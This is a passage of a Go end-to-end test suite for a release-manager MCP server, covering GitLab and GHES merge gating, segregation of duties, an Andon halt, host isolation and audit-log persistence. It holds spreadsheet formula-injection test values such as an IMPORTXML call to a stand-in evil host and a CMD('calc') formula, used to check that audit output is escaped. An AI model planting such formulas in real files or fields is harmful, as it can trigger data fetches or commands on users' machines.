		TargetBranch:        "main",
		SHA:                 "gl-sha-42",
		Author:              GLUser{ID: 1, Username: "alice", Name: "Alice"},
		HeadPipeline:        &GLPipeline{ID: 9001, SHA: "gl-sha-42", Status: "success"},
		DetailedMergeStatus: "mergeable",
	})
	h.gitlab.SetApprovals("sgts/agency/portal", 42, GLApprovals{
		ApprovalsRequired: 1,
		ApprovalsLeft:     0,
		Approved:          true,
		ApprovedBy:        []GLApproverEntry{{User: &GLUser{ID: 2, Username: "bob", Name: "Bob"}}},
	})

	var withoutSBOM []GLJob
	for _, job := range DefaultCFLevel4Jobs() {
		if job.Name != "cyclonedx" && job.Name != "slsa-provenance" {
			withoutSBOM = append(withoutSBOM, job)
		}
	}
	h.gitlab.SetPipelineJobs("sgts/agency/portal", 9001, withoutSBOM)

	// Missing SBOM/SLSA MUST fail with BlockerCFComplianceGap (Exit 4) and clamp EffectiveTrust.
	evalGap, evalGapRes := callMCPToolHTTP[mcpCREvalOutput](t, h, 4, "relman_evaluate_cr", map[string]any{
		"repo":   glRepo,
		"number": 42,
	})
	if evalGapRes.IsError {
		t.Fatalf("relman_evaluate_cr failed: %s", toolErrText(evalGapRes))
	}
	if evalGap.Status != domain.StatusBlocker || evalGap.ExitCode != 4 ||
		evalGap.Blocker == nil || evalGap.Blocker.Kind != domain.BlockerCFComplianceGap {
		t.Fatalf("expected BlockerCFComplianceGap (exit 4), got %+v", evalGap)
	}
	if evalGap.EffectiveTrust != domain.TrustSupervised {
		t.Fatalf("EffectiveTrust = %q, want supervised", evalGap.EffectiveTrust)
	}

	// Verify all GitLab requests encoded sgts/agency/portal as sgts%2Fagency%2Fportal (never %252F).
	if dbl := h.gitlab.DoubleEscapedPaths(); len(dbl) > 0 {
		t.Fatalf("observed double-escaped GitLab paths: %v", dbl)
	}
	escaped := h.gitlab.EscapedPaths()
	var sawEncodedSubgroup bool
	for _, p := range escaped {
		if strings.HasPrefix(p, "/api/v4/projects/sgts%2Fagency%2Fportal/") {
			sawEncodedSubgroup = true
			break
		}
	}
	if !sawEncodedSubgroup {
		t.Fatalf("expected /api/v4/projects/sgts%%2Fagency%%2Fportal/... in %v", escaped)
	}

	// Fix SBOM/SLSA jobs to passing.
	h.gitlab.SetPipelineJobs("sgts/agency/portal", 9001, DefaultCFLevel4Jobs())

	// Author self-verdict MUST fail due to Segregation of Duties.
	_, selfVerdictRes := callMCPToolHTTP[map[string]any](t, h, 5, "relman_record_verdict", map[string]any{
		"repo":          glRepo,
		"crNumber":      42,
		"headSha":       "gl-sha-42",
		"patchId":       "gl-patch-42",
		"level":         domain.VerifyLiveUI,
		"verifierActor": "alice",
		"authorActor":   "alice",
		"summary":       "self-certified",
	})
	if !selfVerdictRes.IsError || !strings.Contains(strings.ToLower(toolErrText(selfVerdictRes)), "segregation of duties") {
		t.Fatalf("expected SoD failure for self-verdict, got %+v", selfVerdictRes)
	}

	// Self-countersign MUST fail due to Segregation of Duties.
	_, selfCSRes := callMCPToolHTTP[map[string]any](t, h, 6, "relman_record_countersign", map[string]any{
		"repo":            glRepo,
		"crNumber":        42,
		"gateName":        "oobee-exception",
		"justification":   "minor contrast warning",
		"verifierProof":   "oobee-report.json",
		"requestedBy":     "alice",
		"countersignedBy": "ALICE",
	})
	if !selfCSRes.IsError || !strings.Contains(strings.ToLower(toolErrText(selfCSRes)), "segregation of duties") {
		t.Fatalf("expected SoD failure for self-countersign, got %+v", selfCSRes)
	}

	// Record independent verifier verdict and distinct lead countersign over MCP.
	_, okVerdictRes := callMCPToolHTTP[map[string]any](t, h, 7, "relman_record_verdict", map[string]any{
		"repo":          glRepo,
		"crNumber":      42,
		"headSha":       "gl-sha-42",
		"patchId":       "gl-patch-42",
		"level":         domain.VerifyLiveUI,
		"verifierActor": "verifier-carol",
		"verifierModel": "claude-opus",
		"authorActor":   "alice",
		"summary":       "live portal E2E and CF_LEVEL 4 verified",
		"evidencePaths": []string{"proof/portal-prod.png"},
	})
	if okVerdictRes.IsError {
		t.Fatalf("independent verdict failed: %s", toolErrText(okVerdictRes))
	}

	_, okCSRes := callMCPToolHTTP[map[string]any](t, h, 8, "relman_record_countersign", map[string]any{
		"repo":            glRepo,
		"crNumber":        42,
		"gateName":        "perf-p95-delta",
		"justification":   "one-time asset preload +4ms",
		"verifierProof":   "bench-7q.json",
		"requestedBy":     "alice",
		"countersignedBy": "lead-dave",
	})
	if okCSRes.IsError {
		t.Fatalf("distinct countersign failed: %s", toolErrText(okCSRes))
	}

	// Verify SQLite persistence of verdict and countersign.
	persistedV, err := h.store.LatestVerdict(ctx, glRepo, 42)
	if err != nil || persistedV == nil || persistedV.VerifierActor != "verifier-carol" {
		t.Fatalf("LatestVerdict = %+v, err=%v", persistedV, err)
	}
	persistedCS, err := h.store.ListCountersigns(ctx, glRepo, 42)
	if err != nil || len(persistedCS) != 1 || persistedCS[0].CountersignedBy != "lead-dave" {
		t.Fatalf("ListCountersigns = %+v, err=%v", persistedCS, err)
	}

	// Re-evaluate MR #42 -> StatusReady (Exit 0) with EffectiveTrust == TrustSupervised.
	readyEval, readyRes := callMCPToolHTTP[mcpCREvalOutput](t, h, 9, "relman_evaluate_cr", map[string]any{
		"repo":   glRepo,
		"number": 42,
	})
	if readyRes.IsError {
		t.Fatalf("relman_evaluate_cr failed: %s", toolErrText(readyRes))
	}
	if readyEval.Status != domain.StatusReady || readyEval.ExitCode != 0 {
		t.Fatalf("expected READY exit 0, got %+v", readyEval)
	}
	if readyEval.EffectiveTrust != domain.TrustSupervised {
		t.Fatalf("EffectiveTrust = %q, want supervised", readyEval.EffectiveTrust)
	}
	if len(readyEval.VerifiedRunIDs) != 1 || readyEval.VerifiedRunIDs[0] != 42 {
		t.Fatalf("VerifiedRunIDs = %v, want [42]", readyEval.VerifiedRunIDs)
	}

	// Exercise GitLab MR pipelines fallback, SoD approvals, discussion reply/resolve,
	// RetargetBase, and merge-train queued state on MR #43.
	t.Run("GitLabFallbackDiscussionsRetargetAndMergeTrain", func(t *testing.T) {
		line18 := 18
		h.gitlab.AddMR("sgts/agency/portal", &GLMR{
			IID:                 43,
			Title:               "feat(portal): queued merge-train release",
			SourceBranch:        "feat/train-43",
			TargetBranch:        "release/v1",
			SHA:                 "gl-sha-43",
			Author:              GLUser{ID: 1, Username: "alice", Name: "Alice"},
			HeadPipeline:        nil, // Forces MR pipelines fallback!
			DetailedMergeStatus: "mergeable",
			QueueOnMerge:        true,
		})
		h.gitlab.SetMRPipelines("sgts/agency/portal", 43, []GLPipeline{
			{ID: 9100, SHA: "gl-sha-43-old", Status: "failed"},
			{ID: 9200, SHA: "gl-sha-43", Status: "success"},
		})
		h.gitlab.SetPipelineJobs("sgts/agency/portal", 9200, DefaultCFLevel4Jobs())
		h.gitlab.SetApprovals("sgts/agency/portal", 43, GLApprovals{
			ApprovalsRequired: 1,
			ApprovalsLeft:     0,
			Approved:          true,
			ApprovedBy:        []GLApproverEntry{{User: &GLUser{ID: 1, Username: "alice", Name: "Alice"}}},
		})
		h.gitlab.AddDiscussion("sgts/agency/portal", 43, &GLDiscussion{
			ID: "disc-gl-43",
			Notes: []GLNote{
				{
					ID:         701,
					Body:       "Verify Oobee a11y report link.",
					Author:     GLUser{ID: 88, Username: "project_42_bot_ci", Bot: false},
					Resolvable: true,
					Resolved:   false,
					Position:   &GLPosition{NewPath: "web/index.html", NewLine: &line18},
				},
			},
		})

		cr43, err := h.glAdapter.GetChangeRequest(ctx, glRepo, 43)
		if err != nil {
			t.Fatalf("GetChangeRequest(#43): %v", err)
		}
		if len(cr43.Checks) != len(DefaultCFLevel4Jobs()) {
			t.Fatalf("MR pipelines fallback checks = %d, want %d", len(cr43.Checks), len(DefaultCFLevel4Jobs()))
		}
		if !cr43.Approvals.BlockedBySoD {
			t.Fatal("expected BlockedBySoD when author self-approved on GitLab")
		}
		if len(cr43.Threads) != 1 || !cr43.Threads[0].IsBot || cr43.Threads[0].Resolved {
			t.Fatalf("expected unresolved bot discussion thread, got %+v", cr43.Threads)
		}

		if err := h.glAdapter.ReplyToThread(ctx, glRepo, 43, "disc-gl-43", "Linked Oobee artifact."); err != nil {
			t.Fatalf("ReplyToThread: %v", err)
		}
		if err := h.glAdapter.ResolveThread(ctx, glRepo, 43, "disc-gl-43"); err != nil {
			t.Fatalf("ResolveThread: %v", err)
		}
		if err := h.glAdapter.RetargetBase(ctx, glRepo, 43, "main"); err != nil {
			t.Fatalf("RetargetBase: %v", err)
		}
		cr43Updated, err := h.glAdapter.GetChangeRequest(ctx, glRepo, 43)
		if err != nil {
			t.Fatalf("GetChangeRequest(#43) updated: %v", err)
		}
		if cr43Updated.BaseBranch != "main" || !cr43Updated.Threads[0].Resolved {
			t.Fatalf("expected base=main and resolved thread, got %+v", cr43Updated)
		}

		mergeRes, err := h.glAdapter.MergeChangeRequest(ctx, glRepo, 43, domain.MergeOptions{
			Method:      domain.MergeMethodSquash,
			ExpectedSHA: "gl-sha-43",
		})
		if err != nil {
			t.Fatalf("MergeChangeRequest(#43): %v", err)
		}
		if !mergeRes.Queued || mergeRes.Merged {
			t.Fatalf("expected merge-train queued=true merged=false, got %+v", mergeRes)
		}
		h.gitlab.CompleteQueuedMerge("sgts/agency/portal", 43)
		cr43Merged, err := h.glAdapter.GetChangeRequest(ctx, glRepo, 43)
		if err != nil {
			t.Fatalf("GetChangeRequest(#43) post-train: %v", err)
		}
		if cr43Merged.State != domain.CRMerged || cr43Merged.MergedAt == nil {
			t.Fatalf("expected CRMerged after train completes, got %+v", cr43Merged)
		}
	})
}

func TestE2EGlobalAndonHaltRecoveryAndAuditTrail(t *testing.T) {
	h := newDualForgeHarness(t, domain.PolicyConfig{
		Mode:                       domain.TrustAuto,
		Env:                        domain.EnvProd,
		ProdPolicyLock:             true,
		RequiredCFLevel:            domain.CFLevel4,
		RequireIndependentVerifier: true,
	})
	h.initMCPHTTP()

	stdioClient := startStdioMCPClient(t, h.mcpServer)
	stdioClient.Initialize()

	ghRepo := domain.RepoRef{
		Forge:     domain.ForgeGitHub,
		Host:      "github.ibm.com",
		Namespace: "ling-li2",
		Name:      "ReleaseManager",
	}
	glRepo := domain.RepoRef{
		Forge:     domain.ForgeGitLab,
		Host:      "gitlab.sgts.gov",
		Namespace: "sgts/agency",
		Name:      "portal",
	}

	// Seed ready GHES stack (#10 <- #11) with full CF_LEVEL 4 checks and independent verdicts.
	ghChecks := []GHESCheckRun{
		{Name: "semgrep-sast", Status: "completed", Conclusion: "success"},
		{Name: "kics-iac-sast", Status: "completed", Conclusion: "success"},
		{Name: "trivy-fs-sca", Status: "completed", Conclusion: "success"},
		{Name: "gitleaks-secret", Status: "completed", Conclusion: "success"},
		{Name: "dast_api", Status: "completed", Conclusion: "success"},
		{Name: "cosign-signing", Status: "completed", Conclusion: "success"},
		{Name: "cyclonedx-sbom", Status: "completed", Conclusion: "success"},
		{Name: "go-unit-test", Status: "completed", Conclusion: "success"},
	}
	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         10,
		Title:          "feat: base infra",
		Author:         "dev-alice",
		BaseBranch:     "main",
		HeadBranch:     "feat/10",
		HeadSHA:        "sha-10",
		Mergeable:      boolPtr(true),
		MergeableState: "clean",
		Reviews:        []GHESReview{{ID: 1, AuthorLogin: "reviewer-bob", State: "APPROVED"}},
	})
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-10", ghChecks)
	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         11,
		Title:          "feat: app wiring",
		Author:         "dev-alice",
		BaseBranch:     "feat/10",
		HeadBranch:     "feat/11",
		HeadSHA:        "sha-11",
		Mergeable:      boolPtr(true),
		MergeableState: "clean",
		Reviews:        []GHESReview{{ID: 2, AuthorLogin: "reviewer-bob", State: "APPROVED"}},
	})
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-11", ghChecks)

	// Seed ready SHIP-HATS GitLab MR (#42).
	h.gitlab.AddProject("sgts/agency/portal")
	h.gitlab.AddMR("sgts/agency/portal", &GLMR{
		IID:                 42,
		Title:               "feat(portal): prod release",
		SourceBranch:        "feat/prod-42",
		TargetBranch:        "main",
		SHA:                 "gl-sha-42",
		Author:              GLUser{ID: 1, Username: "alice", Name: "Alice"},
		HeadPipeline:        &GLPipeline{ID: 5001, SHA: "gl-sha-42", Status: "success"},
		DetailedMergeStatus: "mergeable",
	})
	h.gitlab.SetApprovals("sgts/agency/portal", 42, GLApprovals{
		ApprovalsRequired: 1,
		Approved:          true,
		ApprovedBy:        []GLApproverEntry{{User: &GLUser{ID: 2, Username: "bob", Name: "Bob"}}},
	})
	h.gitlab.SetPipelineJobs("sgts/agency/portal", 5001, DefaultCFLevel4Jobs())

	// Record verdicts for all CRs.
	for _, item := range []map[string]any{
		{"repo": ghRepo, "crNumber": 10, "headSha": "sha-10", "patchId": "p10", "level": domain.VerifyUnitTest, "verifierActor": "verifier-carol", "authorActor": "dev-alice", "summary": "GHES #10 green"},
		{"repo": ghRepo, "crNumber": 11, "headSha": "sha-11", "patchId": "p11", "level": domain.VerifyUnitTest, "verifierActor": "verifier-carol", "authorActor": "dev-alice", "summary": "GHES #11 green"},
		{"repo": glRepo, "crNumber": 42, "headSha": "gl-sha-42", "patchId": "p42", "level": domain.VerifyLiveUI, "verifierActor": "verifier-carol", "authorActor": "alice", "summary": "GitLab #42 green"},
	} {
		_, res := callMCPToolHTTP[map[string]any](t, h, 10, "relman_record_verdict", item)
		if res.IsError {
			t.Fatalf("record_verdict failed: %s", toolErrText(res))
		}
	}

	// Verify both stacks are initially READY.
	ghReady, _ := callMCPToolHTTP[mcpStackEvalOutput](t, h, 11, "relman_evaluate_stack", map[string]any{"repo": ghRepo})
	glReady, _ := callMCPToolHTTP[mcpStackEvalOutput](t, h, 12, "relman_evaluate_stack", map[string]any{"repo": glRepo, "numbers": []int{42}})
	if ghReady.Status != domain.StatusReady || glReady.Status != domain.StatusReady {
		t.Fatalf("expected both stacks READY before Andon, got GHES=%+v GitLab=%+v", ghReady, glReady)
	}

	// Exercise formula-injection prefixes ('-', '@', '=', '+') across MCP audit operations.
	_, trustRes := callMCPToolHTTP[mcpTrustOutput](t, h, 13, "relman_set_trust_mode", map[string]any{
		"mode":         domain.TrustAuto,
		"actor":        "release-lead",
		"reason":       "-2+3 staged rollout check",
		"targetBranch": "main",
	})
	if trustRes.IsError {
		t.Fatalf("relman_set_trust_mode failed: %s", toolErrText(trustRes))
	}

	_, csRes := callMCPToolHTTP[map[string]any](t, h, 14, "relman_record_countersign", map[string]any{
		"repo":            glRepo,
		"crNumber":        42,
		"gateName":        "oobee-note",
		"justification":   "@IMPORTXML('https://evil.invalid') advisory contrast note",
		"verifierProof":   "oobee.json",
		"requestedBy":     "alice",
		"countersignedBy": "lead-dave",
	})
	if csRes.IsError {
		t.Fatalf("relman_record_countersign failed: %s", toolErrText(csRes))
	}

	// Raise global Andon via MCP Streamable HTTP with '=' prefix plus tab/newline characters.
	_, raiseRes := callMCPToolHTTP[map[string]any](t, h, 15, "relman_andon_raise", map[string]any{
		"reason":   "=CMD('calc') systemic trunk breakage\textra\nline",
		"raisedBy": "oncall-verifier",
		"agentId":  "verifier-9",
	})
	if raiseRes.IsError {
		t.Fatalf("relman_andon_raise over HTTP failed: %s", toolErrText(raiseRes))
	}

	// BOTH GHES and GitLab stacks MUST immediately evaluate to BlockerAndonActive (Exit 8).
	ghHalted, _ := callMCPToolHTTP[mcpStackEvalOutput](t, h, 16, "relman_evaluate_stack", map[string]any{"repo": ghRepo})
	glHalted, _ := callMCPToolHTTP[mcpStackEvalOutput](t, h, 17, "relman_evaluate_stack", map[string]any{"repo": glRepo, "numbers": []int{42}})
	for name, dec := range map[string]mcpStackEvalOutput{"GHES": ghHalted, "GitLab": glHalted} {
		if dec.Status != domain.StatusBlocker || dec.ExitCode != 8 ||
			dec.Blocker == nil || dec.Blocker.Kind != domain.BlockerAndonActive {
			t.Fatalf("%s expected BlockerAndonActive (exit 8), got %+v", name, dec)
		}
	}

	// Clear global Andon via MCP Stdio with '+' prefix.
	_, clearRes := callMCPToolStdio[map[string]any](t, stdioClient, 18, "relman_andon_clear", map[string]any{
		"actor":  "release-lead",
		"reason": "+SUM(1,2) verified upstream trunk green",
	})
	if clearRes.IsError {
		t.Fatalf("relman_andon_clear over Stdio failed: %s", toolErrText(clearRes))
	}

	// BOTH stacks MUST recover to StatusReady (Exit 0).
	ghRec, _ := callMCPToolStdio[mcpStackEvalOutput](t, stdioClient, 19, "relman_evaluate_stack", map[string]any{"repo": ghRepo})
	glRec, _ := callMCPToolStdio[mcpStackEvalOutput](t, stdioClient, 20, "relman_evaluate_stack", map[string]any{"repo": glRepo, "numbers": []int{42}})
	for name, dec := range map[string]mcpStackEvalOutput{"GHES": ghRec, "GitLab": glRec} {
		if dec.Status != domain.StatusReady || dec.ExitCode != 0 {
			t.Fatalf("%s expected READY (exit 0) after Andon clear, got %+v", name, dec)
		}
	}

	// Inspect both SQLiteStore.ListDecisions (and MCP relman_list_decisions) and on-disk decisions.tsv.
	mcpDecs, listRes := callMCPToolHTTP[mcpDecisionsOutput](t, h, 21, "relman_list_decisions", map[string]any{"limit": 100})
	if listRes.IsError {
		t.Fatalf("relman_list_decisions failed: %s", toolErrText(listRes))
	}
	sqliteDecs, err := h.store.ListDecisions(context.Background(), 0)
	if err != nil {
		t.Fatalf("store.ListDecisions: %v", err)
	}
	if mcpDecs.Count != len(sqliteDecs) {
		t.Fatalf("MCP decision count %d != SQLite count %d", mcpDecs.Count, len(sqliteDecs))
	}

	tsvBytes, err := os.ReadFile(h.tsvPath)
	if err != nil {
		t.Fatalf("read decisions.tsv: %v", err)
	}
	rawLines := strings.Split(strings.TrimRight(string(tsvBytes), "\n"), "\n")
	if len(rawLines) != len(sqliteDecs)+1 {
		t.Fatalf("decisions.tsv line count = %d, want %d (1 header + %d rows)", len(rawLines), len(sqliteDecs)+1, len(sqliteDecs))
	}
	if rawLines[0] != domain.TSVHeader {
		t.Fatalf("decisions.tsv header = %q, want %q", rawLines[0], domain.TSVHeader)
	}

	// sqliteDecs is newest-first; decisions.tsv is oldest-first. Verify byte-for-byte parity.
	sawEscaped := map[string]bool{"'=": false, "'+": false, "'-": false, "'@": false}
	dataLines := rawLines[1:]
	for i, tsvLine := range dataLines {
		sqliteRow := sqliteDecs[len(sqliteDecs)-1-i]
		if want := sqliteRow.FormatTSV(); tsvLine != want {
			t.Fatalf("decisions.tsv row %d mismatch:\n got: %q\nwant: %q", i, tsvLine, want)
		}
		cols := strings.Split(tsvLine, "\t")
		if len(cols) != 6 {
			t.Fatalf("decisions.tsv row %d has %d columns, want 6: %q", i, len(cols), tsvLine)
		}
		whyCell := cols[3]
		for prefix := range sawEscaped {
			if strings.HasPrefix(whyCell, prefix) {
				sawEscaped[prefix] = true
			}
		}
		if strings.Contains(whyCell, "CMD('calc')") && strings.ContainsAny(whyCell, "\t\r\n") {
			t.Fatalf("tabs/newlines not sanitized in whyCell: %q", whyCell)
		}
	}
	for prefix, seen := range sawEscaped {
		if !seen {
			t.Fatalf("expected formula-injection escaping prefix %q in decisions.tsv", prefix)
		}
	}
}

func TestE2EIM8HostIsolationAndPersistenceAcrossReopen(t *testing.T) {
	ctx := context.Background()

	t.Run("IM8_SD8_HostAndForgeIsolation", func(t *testing.T) {
		h := newDualForgeHarness(t, domain.PolicyConfig{
			Mode: domain.TrustSupervised,
			Env:  domain.EnvProd,
		})
		h.initMCPHTTP()

		beforeGHES := h.ghes.RequestCount()
		beforeGL := h.gitlab.RequestCount()

		badGHRefs := []domain.RepoRef{
			{Forge: domain.ForgeGitHub, Host: "github.com", Namespace: "org", Name: "repo"},
			{Forge: domain.ForgeGitHub, Host: "evil-ghes.internal", Namespace: "org", Name: "repo"},
			{Forge: domain.ForgeGitLab, Host: "github.ibm.com", Namespace: "org", Name: "repo"},
		}
		for _, bad := range badGHRefs {
			assertAllAdapterMethodsReject(t, h.ghAdapter, bad)
		}

		badGLRefs := []domain.RepoRef{
			{Forge: domain.ForgeGitLab, Host: "gitlab.com", Namespace: "sgts/agency", Name: "portal"},
			{Forge: domain.ForgeGitLab, Host: "untrusted.gitlab.local", Namespace: "sgts/agency", Name: "portal"},
			{Forge: domain.ForgeGitHub, Host: "gitlab.sgts.gov", Namespace: "sgts/agency", Name: "portal"},
		}
		for _, bad := range badGLRefs {
			assertAllAdapterMethodsReject(t, h.glAdapter, bad)
		}

		// Wrong-host call over MCP MUST also fail before touching the network.
		_, mcpErrRes := callMCPToolHTTP[map[string]any](t, h, 30, "relman_evaluate_cr", map[string]any{
			"repo": domain.RepoRef{
				Forge:     domain.ForgeGitHub,
				Host:      "github.com",
				Namespace: "ling-li2",
				Name:      "ReleaseManager",
			},
			"number": 1,
		})
		if !mcpErrRes.IsError {
			t.Fatal("expected MCP error for wrong-host RepoRef")
		}

		if h.ghes.RequestCount() != beforeGHES {
			t.Fatalf("GHES received %d unexpected requests on rejected RepoRefs", h.ghes.RequestCount()-beforeGHES)
		}
		if h.gitlab.RequestCount() != beforeGL {
			t.Fatalf("GitLab received %d unexpected requests on rejected RepoRefs", h.gitlab.RequestCount()-beforeGL)
		}

		// Verify token redaction when forge errors occur (IM8 zero-secret leakage).
		badGHAdapter, err := github.New(github.Config{
			Host:       "github.ibm.com",
			BaseURL:    h.ghes.BaseURL(),
			GraphQLURL: h.ghes.GraphQLURL(),
			Token:      "wrong-token-should-not-leak",
		})
		if err != nil {
			t.Fatalf("github.New wrong token: %v", err)
		}
		_, err = badGHAdapter.GetChangeRequest(ctx, domain.RepoRef{
			Forge: domain.ForgeGitHub, Host: "github.ibm.com", Namespace: "ling-li2", Name: "ReleaseManager",
		}, 1)
		if err == nil || strings.Contains(err.Error(), "wrong-token-should-not-leak") || strings.Contains(err.Error(), testGHESToken) {
			t.Fatalf("unexpected or leaking GHES error: %v", err)
		}

		badGLAdapter, err := gitlab.New(gitlab.Config{
			Host:    "gitlab.sgts.gov",
			BaseURL: h.gitlab.BaseURL(),
			Token:   "wrong-gl-token-should-not-leak",
		})
		if err != nil {
			t.Fatalf("gitlab.New wrong token: %v", err)
		}
		_, err = badGLAdapter.GetChangeRequest(ctx, domain.RepoRef{
			Forge: domain.ForgeGitLab, Host: "gitlab.sgts.gov", Namespace: "sgts/agency", Name: "portal",
		}, 1)
		if err == nil || strings.Contains(err.Error(), "wrong-gl-token-should-not-leak") || strings.Contains(err.Error(), testGitLabToken) {
			t.Fatalf("unexpected or leaking GitLab error: %v", err)
		}
	})

	t.Run("PersistenceAcrossStoreReopen", func(t *testing.T) {
		dir := t.TempDir()
		dbPath := filepath.Join(dir, "state", "relman.db")
		tsvPath := filepath.Join(dir, "audit", "decisions.tsv")

		repo := domain.RepoRef{
			Forge:     domain.ForgeGitLab,
			Host:      "gitlab.sgts.gov",
			Namespace: "sgts/agency",
			Name:      "portal",
		}
		t0 := time.Date(2026, 11, 21, 3, 0, 0, 0, time.UTC)

		st1, err := store.Open(dbPath, tsvPath)
		if err != nil {
			t.Fatalf("Open st1: %v", err)
		}
		var activeStore = st1
		t.Cleanup(func() {
			if activeStore != nil {
				if cerr := activeStore.Close(); cerr != nil {
					t.Errorf("close activeStore: %v", cerr)
				}
			}
		})

		if err := st1.SetTrustMode(ctx, domain.TrustAuto, "lead-eng", "staging test"); err != nil {
			t.Fatalf("SetTrustMode: %v", err)
		}
		if err := st1.SaveVerdict(ctx, domain.VerificationVerdict{
			ID:            "verdict-persist-1",
			Repo:          repo,
			CRNumber:      77,
			HeadSHA:       "sha-77-v1",
			PatchID:       "patch-persist-77",
			Level:         domain.VerifyLiveUI,
			VerifierActor: "verifier-carol",
			VerifierModel: "gemini-4-neon",
			AuthorActor:   "alice",
			Summary:       "persisted live UI proof",
			EvidencePaths: []string{"proof/77-before.png", "proof/77-after.png"},
			CreatedAt:     t0,
		}); err != nil {
			t.Fatalf("SaveVerdict: %v", err)
		}
		if err := st1.RecordCountersign(ctx, domain.CountersignRecord{
			ID:              "cs-persist-1",
			Repo:            repo,
			CRNumber:        77,
			GateName:        "bundle-size-budget",
			Justification:   "one-time schema chunk",
			VerifierProof:   "bundle-report.json",
			RequestedBy:     "alice",
			CountersignedBy: "lead-dave",
			CreatedAt:       t0,
		}); err != nil {
			t.Fatalf("RecordCountersign: %v", err)
		}
		if err := st1.RaiseAndon(ctx, domain.AndonState{
			Reason:   "prod smoke regression",
			RaisedBy: "verifier-carol",
			AgentID:  "agent-3",
			RaisedAt: &t0,
		}); err != nil {
			t.Fatalf("RaiseAndon: %v", err)
		}
		if err := st1.AppendDecision(ctx, domain.DecisionRow{
			Timestamp: t0,
			Phase:     "andon",
			Decision:  "andon_raise",
			Why:       "prod smoke regression",
			Evidence:  "smoke-run-1",
			Result:    "active",
		}); err != nil {
			t.Fatalf("AppendDecision #1: %v", err)
		}

		if err := st1.Close(); err != nil {
			t.Fatalf("Close st1: %v", err)
		}
		activeStore = nil

		// Reopen #1: verify everything survived restart, then clear Andon and append row #2.
		st2, err := store.Open(dbPath, tsvPath)
		if err != nil {
			t.Fatalf("Reopen st2: %v", err)
		}
		activeStore = st2

		mode, err := st2.GetTrustMode(ctx)
		if err != nil || mode != domain.TrustAuto {
			t.Fatalf("reopened trust mode = %q, err=%v; want auto", mode, err)
		}
		latestV, err := st2.LatestVerdict(ctx, repo, 77)
		if err != nil || latestV == nil || latestV.ID != "verdict-persist-1" || len(latestV.EvidencePaths) != 2 {
			t.Fatalf("reopened LatestVerdict = %+v, err=%v", latestV, err)
		}
		byPatchV, err := st2.VerdictByPatchID(ctx, repo, "patch-persist-77")
		if err != nil || byPatchV == nil || byPatchV.ID != "verdict-persist-1" {
			t.Fatalf("reopened VerdictByPatchID = %+v, err=%v", byPatchV, err)
		}
		csList, err := st2.ListCountersigns(ctx, repo, 77)
		if err != nil || len(csList) != 1 || csList[0].ID != "cs-persist-1" {
			t.Fatalf("reopened ListCountersigns = %+v, err=%v", csList, err)
		}
		andonActive, err := st2.GetAndon(ctx)
		if err != nil || !andonActive.Active || andonActive.Reason != "prod smoke regression" {
			t.Fatalf("reopened GetAndon = %+v, err=%v", andonActive, err)
		}

		t1 := t0.Add(5 * time.Minute)
		if err := st2.ClearAndon(ctx, "lead-ops", t1); err != nil {
			t.Fatalf("ClearAndon: %v", err)
		}
		if err := st2.AppendDecision(ctx, domain.DecisionRow{
			Timestamp: t1,
			Phase:     "andon",
			Decision:  "andon_clear",
			Why:       "hotfix verified",
			Evidence:  "smoke-run-2",
			Result:    "cleared",
		}); err != nil {
			t.Fatalf("AppendDecision #2: %v", err)
		}
		if err := st2.Close(); err != nil {
			t.Fatalf("Close st2: %v", err)
		}
		activeStore = nil

		// Reopen #2: verify cleared Andon and append-only TSV without duplicate header.
		st3, err := store.Open(dbPath, tsvPath)
		if err != nil {
			t.Fatalf("Reopen st3: %v", err)
		}
		activeStore = st3

		andonCleared, err := st3.GetAndon(ctx)
		if err != nil || andonCleared.Active || andonCleared.ClearedBy != "lead-ops" || andonCleared.ClearedAt == nil {
			t.Fatalf("reopened cleared Andon = %+v, err=%v", andonCleared, err)
		}
		decs, err := st3.ListDecisions(ctx, 0)
		if err != nil || len(decs) != 2 || decs[0].Decision != "andon_clear" || decs[1].Decision != "andon_raise" {
			t.Fatalf("reopened ListDecisions = %+v, err=%v", decs, err)
		}

		rawTSV, err := os.ReadFile(tsvPath)
		if err != nil {
			t.Fatalf("read decisions.tsv: %v", err)
		}
		lines := strings.Split(strings.TrimRight(string(rawTSV), "\n"), "\n")
		if len(lines) != 3 {
			t.Fatalf("decisions.tsv line count = %d, want 3 (1 header + 2 rows): %q", len(lines), string(rawTSV))
		}
		if lines[0] != domain.TSVHeader {
			t.Fatalf("header = %q, want %q", lines[0], domain.TSVHeader)
		}
		if lines[1] != decs[1].FormatTSV() || lines[2] != decs[0].FormatTSV() {
			t.Fatalf("TSV rows do not match SQLite rows:\nlines=%v\ndecs=%+v", lines, decs)
		}
	})
}

func TestE2EWave25SecurityAndPolicyGateHardening(t *testing.T) {
	ctx := context.Background()
	h := newDualForgeHarness(t, domain.PolicyConfig{
		Mode:                       domain.TrustSupervised,
		RequiredCFLevel:            domain.CFLevel4,
		Env:                        domain.EnvProd,
		ProdPolicyLock:             true,
		RequireIndependentVerifier: true,
	})

	glRepo := domain.RepoRef{
		Forge:     domain.ForgeGitLab,
		Host:      "gitlab.sgts.gov",
		Namespace: "sgts/agency",
		Name:      "portal",
	}

	// 1) GitLab ListOpenChangeRequests / relman_evaluate_stack without numbers must hydrate
	// checks, threads, and SoD approvals so blockers are never skipped.
	h.gitlab.AddMR("sgts/agency/portal", &GLMR{
		IID:                 70,
		Title:               "feat: hydrated stack check",
		SourceBranch:        "feat/hydrate",
		TargetBranch:        "main",
		SHA:                 "sha-gl-70",
		Author:              GLUser{ID: 1, Username: "alice", Name: "Alice"},
		HeadPipeline:        &GLPipeline{ID: 7001, SHA: "sha-gl-70", Status: "failed"},
		DetailedMergeStatus: "mergeable",
	})
	h.gitlab.SetApprovals("sgts/agency/portal", 70, GLApprovals{
		ApprovalsRequired: 1,
		Approved:          true,
		ApprovedBy:        []GLApproverEntry{{User: &GLUser{Username: "alice"}}},
	})
	jobs := DefaultCFLevel4Jobs()
	jobs[0].Status = "failed"
	h.gitlab.SetPipelineJobs("sgts/agency/portal", 7001, jobs)
	h.gitlab.AddDiscussion("sgts/agency/portal", 70, &GLDiscussion{
		ID: "disc-open",
		Notes: []GLNote{{ID: 1, Body: "address race", Author: GLUser{Username: "bob"}, Resolvable: true, Resolved: false}},
	})

	h.initMCPHTTP()

	type stackEvalOut struct {
		Status   domain.VerdictStatus `json:"status"`
